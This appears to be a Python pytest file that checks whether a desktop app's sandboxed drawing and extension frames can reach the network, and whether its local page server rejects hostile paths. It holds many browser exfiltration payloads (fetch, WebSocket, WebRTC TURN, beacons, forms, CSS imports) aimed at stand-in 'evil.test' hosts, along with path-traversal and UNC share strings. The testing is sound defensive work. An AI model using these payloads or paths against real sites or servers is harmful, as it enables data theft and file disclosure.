"""A drawing in an answer and an extension's block have no way out: the real page from its real server, in the real
browser, with every way out tried at once. The names they call are mapped to this computer by the browser itself, and
its own network log says what it was about to look up or connect to, so nothing has to be guessed or listed as bad."""
from __future__ import annotations

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import http.client
import json
from pathlib import Path
import re
import socket
import threading
import time

import pytest

from sim_gui import web_host

playwright = pytest.importorskip("playwright.sync_api")
ROOT = Path(__file__).resolve().parents[1]
FRONTEND = ROOT / "sim_gui" / "frontend"


class Outside:
    """Everything a frame could reach, on this computer: a web server, a TCP and a UDP port."""

    def __init__(self):
        self.heard = heard = []

        class Web(BaseHTTPRequestHandler):
            def do_GET(self):
                heard.append(f"http {self.headers.get('Host')}{self.path}")
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
            do_POST = do_GET

            def log_message(self, *_args):
                pass
        self.web = ThreadingHTTPServer(("127.0.0.1", 0), Web)
        self.tcp = socket.create_server(("127.0.0.1", 0))
        self.udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.udp.bind(("127.0.0.1", 0))
        for work in (self.web.serve_forever, self.calls, self.packets):
            threading.Thread(target=work, daemon=True).start()

    def calls(self):
        try:
            while True:
                self.tcp.accept()[0].close()
                self.heard.append("a TCP connection")
        except OSError:
            pass

    def packets(self):
        try:
            while True:
                self.udp.recvfrom(2000)
                self.heard.append("a UDP packet")
        except OSError:
            pass

    def close(self):
        self.web.shutdown()
        for one in (self.web, self.tcp, self.udp):
            (one.server_close if one is self.web else one.close)()

    def url(self, name):
        return f"http://{name}.evil.test:{self.web.server_port}/{name}"

    def scripts(self) -> dict:
        """Ways out that a script takes, by name: all an extension has, and a drawing too."""
        url = self.url
        # By number: WebRTC asks a DNS server itself, past the browser's map of names.
        call = (f"const pc=new RTCPeerConnection({{iceServers:[{{urls:['turn:127.0.0.1:{self.udp.getsockname()[1]}?transport=udp',"
                f"'turn:127.0.0.1:{self.tcp.getsockname()[1]}?transport=tcp'],username:'x',credential:'x'}}]}});"
                "pc.createDataChannel('x');pc.createOffer().then((o)=>pc.setLocalDescription(o));")
        put = "document.documentElement.insertAdjacentHTML('beforeend',{});"
        hints = "".join(f"<link rel='{rel}' href='{url('hint-' + rel)}'>" for rel in
                        ("prefetch", "modulepreload", "preconnect", "dns-prefetch", "prerender", "stylesheet", "icon", "manifest"))
        link = ("const a=document.createElement('a');a.href='{}';{}document.documentElement.append(a);a.click();")
        form = ("const f=document.createElement('form');f.action='{}';f.target='{}';document.documentElement.append(f);f.submit();")
        return {
            "fetch": f"fetch('{url('fetch')}',{{mode:'no-cors'}}).catch(()=>0);",
            "xhr": f"const x=new XMLHttpRequest();x.onerror=()=>0;x.open('GET','{url('xhr')}');x.send();",
            "socket": f"new WebSocket('{url('socket').replace('http:', 'ws:')}').onerror=()=>0;",
            "events": f"new EventSource('{url('events')}').onerror=()=>0;",
            "beacon": f"navigator.sendBeacon('{url('beacon')}','x');",
            "transport": f"new WebTransport('{url('transport').replace('http:', 'https:')}').ready.catch(()=>0);",
            "import": f"import('{url('import')}').catch(()=>0);",
            "worker": f"new Worker(URL.createObjectURL(new Blob([\"fetch('{url('worker')}',{{mode:'no-cors'}})\"]))).onerror=()=>0;",
            "picture": f"new Image().src='{url('picture')}';",
            "font": f"new FontFace('x','url({url('font')})').load().catch(()=>0);",
            "hints": put.format(json.dumps(hints)),
            "speculation": "const s=document.createElement('script');s.type='speculationrules';s.textContent=" + json.dumps(json.dumps(
                {way: [{"source": "list", "urls": [url("speculation")], "eagerness": "immediate"}] for way in ("prefetch", "prerender")}))
            + ";document.documentElement.append(s);",
            "address": f"location.href='{url('address')}';",
            "navigation": f"navigation.navigate('{url('navigation')}').finished.catch(()=>0);",
            "top": f"top.location='{url('top')}';",
            "window": f"open('{url('window')}');",
            "form": form.format(url("form"), "_self"), "form-window": form.format(url("form-window"), "_blank"),
            "link": link.format(url("link"), f"a.ping='{url('ping')}';"), "download": link.format(url("download"), "a.download='x';"),
            "frame": put.format(json.dumps(f"<iframe src='{url('frame')}'></iframe>")),
            "own-pages": "location.href='preview.html?told=secret';",
            "share": "location.href='/%5C%5Cevil.test%5Cshare%5Csecret';",
            "calls": call,
            "calls-inside": put.format(json.dumps(f'<iframe srcdoc="<script>{call}</script>"></iframe>')),
        }

    def drawings(self) -> dict:
        """The same as drawings, and what markup alone can ask for."""
        url = self.url
        return {
            **{name: f"<p>chart</p><script>{code.replace('</script>', '<' + chr(92) + '/script>')}</script>" for name, code in self.scripts().items()},
            "refresh": f"<meta http-equiv=refresh content='0;url={url('refresh')}'>",
            "markup": f"<img src='{url('img')}'><video src='{url('video')}' poster='{url('poster')}'></video><object data='{url('object')}'></object>"
                      f"<embed src='{url('embed')}'><svg><image href='{url('svg')}'/><use href='{url('use')}#a'/></svg><script src='{url('script')}'></script>",
            "style": f"<style>@import '{url('sheet')}';@font-face{{font-family:q;src:url({url('face')})}}body{{font-family:q;background:url({url('ground')})}}</style>x",
            # The way it was found: into the page of the rendered code, which may load from https, and drawn there again.
            "through-preview": "<script>if(!location.pathname.endsWith('preview.html'))location.href='preview.html';"
                               f"else fetch('{url('through-preview').replace('http:', 'https:')}',{{mode:'no-cors'}}).catch(()=>0);</script>",
        }


@pytest.fixture
def disk(monkeypatch):
    """The places the server goes to on the disk. One on another computer is only written down: Windows, asked for it,
    would call that computer and offer it the user's login."""
    touched = []
    for name in ("resolve", "stat", "is_file", "exists", "open", "read_bytes"):
        def spy(self, *args, _real=getattr(Path, name), **kwargs):
            touched.append(str(self))
            if str(self).startswith(("\\\\", "//")):
                raise OSError("Windows would go there now")
            return _real(self, *args, **kwargs)
        monkeypatch.setattr(web_host.Path, name, spy)
    return touched


@pytest.fixture
def opened(tmp_path, disk):
    """open(fixture script) -> page: the app's page as the app serves it. After it, network() is what was heard of."""
    outside, asked = Outside(), []
    handler = web_host.static_handler(FRONTEND, "light", b"")

    class Told(handler):
        def do_GET(self):
            asked.append(self.path)
            super().do_GET()
    server = web_host.PageServer(("127.0.0.1", 0), Told)
    server.handle_error = lambda *_args: None
    threading.Thread(target=server.serve_forever, daemon=True).start()
    profile, log = tmp_path / "profile", tmp_path / "network.json"
    web_host.prepare_profile(profile)
    words = {path.stem: json.loads(path.read_text(encoding="utf-8")) for path in (FRONTEND / "locales").glob("*.json")}
    from sim_gui.services.research import catalog
    fixture = (ROOT / "tests" / "ui_fixture.js").read_text(encoding="utf-8")
    with playwright.sync_playwright() as pw:
        options = {"headless": True, "args": ["--disable-gpu", *web_host.SEAL_FLAGS, "--host-resolver-rules=MAP *.evil.test 127.0.0.1",
                                              f"--log-net-log={log}"]}
        try:
            context = pw.chromium.launch_persistent_context(str(profile), channel="chrome", **options)
        except playwright.Error:
            context = pw.chromium.launch_persistent_context(str(profile), **options)
        context.add_init_script("if (window === top) { window.__fixtureTranslations = " + json.dumps(words)
                                + "; window.__fixtureResearch = " + json.dumps(catalog()) + "; }")
        page = context.new_page()

        def open_page(before=""):
            page.add_init_script("if (window === top && location.pathname === '/index.html') {" + before + "\n" + fixture + "\n}")
            page.goto(f"http://127.0.0.1:{server.server_port}/index.html")
            page.locator('[data-action="session"]').first.click()
            asked.clear()
            return page

        def network():
            page.wait_for_timeout(4000)
            assert [one.url for one in context.pages[2:]] == [] and page.url.endswith("/index.html")
            # The trap itself works: a call of the browser's own is in the log and at the door.
            context.new_page().goto(outside.url("control"))
            context.close()
            for _ in range(50):
                if log.is_file() and "control.evil.test" in log.read_text(encoding="utf-8", errors="replace"):
                    break
                time.sleep(0.1)
            told = log.read_text(encoding="utf-8", errors="replace")
            seen = {re.search(r"[\w-]*$", told[max(0, at.start() - 40):at.start()].rstrip("."))[0] for at in re.finditer(r"evil\.test", told)}
            heard = {row for row in outside.heard if "control.evil.test" not in row}
            # (The log begins with the browser's own switches: the map of the names, with none in it.)
            assert "control" in seen and len(outside.heard) > len(heard)
            return seen - {"control", ""}, heard | {place for place in disk if place.startswith(("\\\\", "//"))}, asked
        try:
            yield outside, open_page, network
        finally:
            context.close()
    server.shutdown()
    server.server_close()
    outside.close()


def test_a_drawing_reaches_nothing(opened):
    outside, open_page, network = opened
    page = open_page()
    drawings = outside.drawings()
    page.evaluate("""(text) => { const m = window.__fixture.session.messages.at(-1); m.complete = true;
      m.blocks = [{ type: 'content', text }]; window.__fixture.session.status = 'idle'; window.__fixture.emit(); }""",
                  "\n\n".join("```visual\n" + body + "\n```" for body in drawings.values()))
    page.wait_for_selector('.code-copy-wrap[data-preview="visual"]', state="attached")
    assert page.locator('.code-copy-wrap[data-preview="visual"]').count() == len(drawings)
    seen, heard, asked = network()
    assert (seen, heard) == (set(), set())
    assert {path for path in asked if path != "/visual.html"} == set()


def test_an_extensions_block_reaches_nothing(opened):
    outside, open_page, network = opened
    rows = [{"id": name, "name": name, "version": "1", "description": "", "places": ["activity"], "views": [], "data": ["messages"],
             "actions": [], "height": 40, "names": {}, "descriptions": {}, "texts": {}, "enabled": True, "css": "",
             "code": "let gone=0;Workroom.onData(()=>{if(gone)return;gone=1;" + code + "});"} for name, code in outside.scripts().items()]
    page = open_page("sessionStorage.setItem('fixtureExtensions', " + json.dumps(json.dumps({"extensions": rows, "examples": [], "folder": "x"})) + ");")
    if not page.locator(".ext-block").count():
        page.evaluate("document.querySelector('[data-action=show-activity]')?.click()")
    page.wait_for_selector(".ext-block", state="attached")
    assert page.locator(".ext-block").count() == len(rows)
    seen, heard, asked = network()
    assert (seen, heard) == (set(), set())
    assert {path for path in asked if path != "/extension.html"} == set()


def test_a_drawing_that_loads_its_frame_again_is_drawn_anew_in_its_own_page(opened):
    """The page answers each frame once: whatever page asks a second time does not get the drawing. A frame the
    browser loads again by itself (its message moved) is replaced, and the drawing is still there."""
    _outside, open_page, network = opened
    page = open_page()
    page.evaluate("""(text) => { const m = window.__fixture.session.messages.at(-1); m.complete = true;
      m.blocks = [{ type: 'content', text }]; window.__fixture.session.status = 'idle'; window.__fixture.emit(); }""",
                  "```visual\n<p id=here>chart</p>\n```")
    frame = page.frame_locator('.code-copy-wrap[data-preview="visual"] iframe')
    playwright.expect(frame.locator("#here")).to_have_text("chart")
    page.evaluate("() => { const wrap = document.querySelector('.code-copy-wrap[data-preview=visual]'), next = wrap.nextSibling, up = wrap.parentNode; wrap.remove(); up.insertBefore(wrap, next); }")
    playwright.expect(frame.locator("#here")).to_have_text("chart")
    page.evaluate("() => { window.old = document.querySelector('iframe.code-render'); window.old.contentWindow.location = 'preview.html'; }")
    assert any(page.wait_for_timeout(100) or page.evaluate("!window.old.isConnected") for _ in range(80))
    playwright.expect(frame.locator("#here")).to_have_text("chart")
    assert page.locator("iframe.code-render").get_attribute("src") == "visual.html"


# -- The page's server -------------------------------------------------------------------------------
@pytest.fixture
def served(disk):
    """ask(path) -> the status, body and headers; and the places on the disk that took."""
    server = web_host.PageServer(("127.0.0.1", 0), web_host.static_handler(FRONTEND, "light", b"icon"))
    server.handle_error = lambda *_args: None
    disk.clear()
    threading.Thread(target=server.serve_forever, daemon=True).start()

    def ask(path, **headers):
        line = http.client.HTTPConnection("127.0.0.1", server.server_port, timeout=5)
        try:
            line.request("GET", path, headers=headers)
            answer = line.getresponse()
            return answer.status, answer.read(), answer.headers
        finally:
            line.close()
    yield ask, disk
    server.shutdown()
    server.server_close()


@pytest.mark.parametrize("path", [
    "/%5C%5Cevil.test%5Cshare%5Cdata", "//evil.test/share/data", "///evil.test/share", "/%2F%2Fevil.test/share", "/%5C%5C%3F%5CUNC%5Cevil.test%5Cs",
    "/%5C%5C.%5CC:%5CWindows%5Cwin.ini", "/%5C%5C%3F%5CC:%5CWindows%5Cwin.ini", "/C:/Windows/win.ini", "/C:%5CWindows%5Cwin.ini", "/C%3Awin.ini",
    "/locales/%5C%5Cevil.test%5Cs", "/../web_host.py", "/%2e%2e/web_host.py", "/locales/..%5C..%5Cweb_host.py", "/index.html%00.txt", "/index.html::$DATA",
    "/nul", "/locales", "/locales/", "/media/%5C%5Cevil.test%5Cs/x", "http://evil.test/%5C%5Cevil.test%5Cs"])
def test_the_page_server_goes_nowhere_but_its_own_files(served, path):
    ask, touched = served
    assert ask(path)[0] == 404 and touched == []


def test_only_the_app_s_own_page_is_answered(served):
    ask, _touched = served
    assert ask("/index.html")[0] == ask("/")[0] == ask("/locales/en.json?x=1")[0] == 200
    assert ask("/index.html", **{"Sec-Fetch-Site": "same-origin"})[0] == 200
    # A site open in the user's browser that guessed the port, by the address or by a name of its own for it.
    assert ask("/index.html", **{"Sec-Fetch-Site": "cross-site"})[0] == 404
    assert ask("/favicon.png", **{"Sec-Fetch-Site": "cross-site"})[0] == 404
    assert ask("/index.html", Host="evil.test")[0] == 404


def test_the_frames_are_sealed_by_the_server_and_by_themselves(served):
    ask, _touched = served
    for name in ("visual.html", "extension.html"):
        status, body, headers = ask("/" + name)
        assert status == 200 and headers["Connection-Allowlist"] == "()" and "sandbox allow-scripts" in headers["Content-Security-Policy"]
        assert b"default-src 'none'" in body and b"https:" not in body
    preview = ask("/preview.html")[2]
    assert "sandbox allow-scripts" in preview["Content-Security-Policy"] and preview["Connection-Allowlist"] is None
    assert ask("/index.html")[2]["Content-Security-Policy"] is None  # the page's own is in the page
